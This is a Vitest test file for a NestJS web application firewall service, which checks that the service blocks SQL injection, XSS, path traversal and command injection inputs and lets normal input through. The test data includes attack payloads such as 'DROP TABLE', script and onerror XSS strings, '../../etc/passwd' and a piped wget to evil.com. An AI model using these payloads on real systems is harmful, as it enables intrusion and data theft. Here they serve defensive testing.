import { describe, it, expect, vi, beforeEach, afterEach } from 'vitest';
import type { Mocked } from 'vitest';

import { Test, TestingModule } from '@nestjs/testing';
import { WafService } from './waf.service';
import { AuditService } from '../audit/audit.service';

describe('WafService', () => {
  let service: WafService;
  let auditService: Mocked<AuditService>;

  beforeEach(async () => {
    const module: TestingModule = await Test.createTestingModule({
      providers: [
        WafService,
        {
          provide: AuditService,
          useValue: {
            log: vi.fn().mockResolvedValue(undefined),
          },
        },
      ],
    }).compile();

    service = module.get<WafService>(WafService);
    auditService = module.get(AuditService);
  });

  afterEach(() => {
    vi.clearAllMocks();
  });

  // ══════════════════════════════════════════════
  // 1. SQL INJECTION
  // ══════════════════════════════════════════════
  describe('SQL Injection', () => {
    it('debe detectar UNION SELECT', () => {
      const r = service.inspect("' UNION SELECT * FROM users --");
      expect(r.blocked).toBe(true);
      expect(r.threat).toBe('SQL_INJECTION');
    });

    it('debe detectar OR 1=1', () => {
      const r = service.inspect("admin' OR '1'='1");
      expect(r.blocked).toBe(true);
      expect(r.threat).toBe('SQL_INJECTION');
    });

    it('debe detectar DROP TABLE', () => {
      const r = service.inspect("'; DROP TABLE users; --");
      expect(r.blocked).toBe(true);
      expect(r.threat).toBe('SQL_INJECTION');
    });

    it('debe detectar time-based (SLEEP)', () => {
      const r = service.inspect("1' AND SLEEP(5) --");
      expect(r.blocked).toBe(true);
      expect(r.threat).toBe('SQL_INJECTION');
    });
  });

  // ══════════════════════════════════════════════
  // 2. XSS
  // ══════════════════════════════════════════════
  describe('XSS', () => {
    it('debe detectar <script>', () => {
      const r = service.inspect('<script>alert("xss")</script>');
      expect(r.blocked).toBe(true);
      expect(r.threat).toBe('XSS');
    });

    it('debe detectar javascript: URI', () => {
      const r = service.inspect('javascript:alert(1)');
      expect(r.blocked).toBe(true);
      expect(r.threat).toBe('XSS');
    });

    it('debe detectar onerror=', () => {
      const r = service.inspect('<img src=x onerror=alert(1)>');
      expect(r.blocked).toBe(true);
      expect(r.threat).toBe('XSS');
    });

    it('debe detectar <iframe>', () => {
      const r = service.inspect('<iframe src="evil.com"></iframe>');
      expect(r.blocked).toBe(true);
      expect(r.threat).toBe('XSS');
    });
  });

  // ══════════════════════════════════════════════
  // 3. PATH TRAVERSAL
  // ══════════════════════════════════════════════
  describe('Path Traversal', () => {
    it('debe detectar ../', () => {
      const r = service.inspect('../../etc/passwd');
      expect(r.blocked).toBe(true);
      expect(r.threat).toBe('PATH_TRAVERSAL');
    });

    it('debe detectar /etc/passwd directo', () => {
      const r = service.inspect('/etc/passwd');
      expect(r.blocked).toBe(true);
      expect(r.threat).toBe('PATH_TRAVERSAL');
    });
  });

  // ══════════════════════════════════════════════
  // 4. COMMAND INJECTION
  // ══════════════════════════════════════════════
  describe('Command Injection', () => {
   it('debe detectar ; cat', () => {
  const r = service.inspect('archivo.txt; cat datos.txt');
  expect(r.blocked).toBe(true);
  expect(r.threat).toBe('COMMAND_INJECTION');
});

    it('debe detectar | wget', () => {
      const r = service.inspect('foo | wget http://evil.com');
      expect(r.blocked).toBe(true);
      expect(r.threat).toBe('COMMAND_INJECTION');
    });
  });

  // ══════════════════════════════════════════════
  // 5. TRÁFICO LEGÍTIMO
  // ══════════════════════════════════════════════
  describe('tráfico legítimo', () => {
    it('NO debe bloquear un email normal', () => {
      const r = service.inspect('admin@intis.com');
      expect(r.blocked).toBe(false);
    });

    it('NO debe bloquear una contraseña normal', () => {
      const r = service.inspect('admin123');
      expect(r.blocked).toBe(false);
    });

    it('NO debe bloquear un nombre con tilde', () => {
      const r = service.inspect('María Fernanda Torres');
      expect(r.blocked).toBe(false);
    });

    it('NO debe bloquear texto con números', () => {
      const r = service.inspect('Firewall Perimetral HQ v2.0');
      expect(r.blocked).toBe(false);
    });

    it('NO debe bloquear null o undefined', () => {
      expect(service.inspect(null as any).blocked).toBe(false);
      expect(service.inspect(undefined as any).blocked).toBe(false);
    });
  });

  // ══════════════════════════════════════════════
  // 6. INSPECCIÓN DE OBJETOS
  // ══════════════════════════════════════════════
  describe('inspectObject', () => {
    it('debe detectar amenaza en body anidado', () => {
      const r = service.inspectObject(
        {
          email: 'admin@intis.com',
          payload: { nested: '<script>alert(1)</script>' },
        },
        'body',
      );
      expect(r.blocked).toBe(true);
      expect(r.threat).toBe('XSS');
    });

    it('NO debe bloquear objeto limpio', () => {
      const r = service.inspectObject(
        { email: 'admin@intis.com', password: 'admin123' },
        'body',
      );
      expect(r.blocked).toBe(false);
    });

    it('debe detectar amenaza en arreglo', () => {
      const r = service.inspectObject(
        { items: ['ok', 'mal', '../../etc/passwd'] },
        'body',
      );
      expect(r.blocked).toBe(true);
      expect(r.threat).toBe('PATH_TRAVERSAL');
    });
  });

  // ══════════════════════════════════════════════
  // 7. LOG DE BLOQUEO
  // ══════════════════════════════════════════════
  describe('logBlock', () => {
    it('debe persistir en audit con severity critical', async () => {
      await service.logBlock(
        1,
        '10.0.0.1',
        '/api/login',
        'POST',
        {
          blocked: true,
          threat: 'SQL_INJECTION',
          matchedPattern: 'UNION SELECT',
          payload: "' UNION SELECT",
        },
      );

      expect(auditService.log).toHaveBeenCalledWith(
        1,
        expect.stringContaining('WAF BLOQUEÓ SQL_INJECTION'),
        'critical',
      );
    });
  });
});